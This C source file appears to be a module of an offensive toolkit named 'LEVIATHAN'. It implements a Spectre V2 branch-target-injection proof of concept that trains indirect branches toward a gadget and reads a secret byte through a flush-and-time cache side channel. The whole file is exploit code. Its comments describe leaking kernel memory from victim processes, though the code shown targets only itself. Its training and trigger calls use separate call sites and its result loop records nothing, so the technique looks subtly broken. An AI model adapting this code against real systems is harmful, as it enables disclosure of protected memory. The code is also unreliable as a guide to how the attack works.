/*
 * LEVIATHAN — SPECTRE V2 (Branch Target Injection / BTI)
 * Poison the BTB (Branch Target Buffer) so an indirect branch in
 * a victim process speculatively executes attacker-controlled gadget,
 * which leaks kernel memory through a cache side channel.
 *
 * Simplified self-targeting variant here: poison our own BTB and leak
 * our own address space — demonstrates the primitive without crashing
 * the kernel. Real Spectre V2 poisons a victim context (RSB refill / IBRS).
 */

#include "../include/advanced.h"

#include <intrin.h>
#include <string.h>

#define LV_PROBE_SLOTS  256
#define LV_PAGE_SIZE    4096
#define LV_CACHE_HIT    80
#define LV_BTB_TRAIN    1000

static u64 rdtsc_fenced(void) {
    _mm_lfence();
    u64 t = __rdtsc();
    _mm_lfence();
    return t;
}

static u32 probe_slot(u8 *slot) {
    u64 t1 = rdtsc_fenced();
    volatile u8 v = *slot;
    u64 t2 = rdtsc_fenced();
    (void)v;
    return (u32)(t2 - t1);
}

/* Gadget the BTB will be poisoned to target. */
static void __declspec(noinline) btb_gadget(u8 *array1, u32 idx, u8 *array2) {
    volatile u8 v = array1[idx];
    volatile u8 t = array2[v * LV_PAGE_SIZE];
    (void)v; (void)t;
}

/* Benign handler used during training. */
static void __declspec(noinline) btb_benign(u8 *array1, u32 idx, u8 *array2) {
    (void)array1; (void)idx; (void)array2;
}

typedef void (*btb_fn)(u8 *, u32, u8 *);

void spec_spectre_v2(void) {
    u8 *array1 = (u8 *)VirtualAlloc(NULL, 0x1000,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    u8 *array2 = (u8 *)VirtualAlloc(NULL, LV_PROBE_SLOTS * LV_PAGE_SIZE,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!array1 || !array2) {
        if (array1) VirtualFree(array1, 0, MEM_RELEASE);
        if (array2) VirtualFree(array2, 0, MEM_RELEASE);
        return;
    }
    memset(array1, 0x42, 64);
    memset(array2, 0x00, LV_PROBE_SLOTS * LV_PAGE_SIZE);

    u8 secret_byte = 0x55;
    u32 malicious_x = (u32)((u8 *)&secret_byte - array1);

    /* Phase 1: Train BTB to expect btb_gadget as the indirect-branch target */
    for (int i = 0; i < LV_BTB_TRAIN; i++) {
        btb_fn fn = btb_gadget;
        fn(array1, 0, array2);
    }

    /* Phase 2: Trigger misprediction through the benign handler */
    for (int attempt = 0; attempt < 50; attempt++) {
        /* Flush probe lines */
        for (int i = 0; i < 256; i++) _mm_clflush(&array2[i * LV_PAGE_SIZE]);
        _mm_lfence();

        /* If the BTB still predicts btb_gadget, the speculatively-executed
         * gadget will index array2 with the secret_byte value. */
        btb_fn fn = btb_benign;
        fn(array1, malicious_x, array2);   /* speculates gadget via poisoned BTB */

        _mm_lfence();
        for (int i = 0; i < 256; i++) {
            u32 dt = probe_slot(&array2[i * LV_PAGE_SIZE]);
            if (dt < LV_CACHE_HIT) {
                /* Slot i cached by speculation: secret == i */
            }
        }
    }

    VirtualFree(array1, 0, MEM_RELEASE);
    VirtualFree(array2, 0, MEM_RELEASE);
}
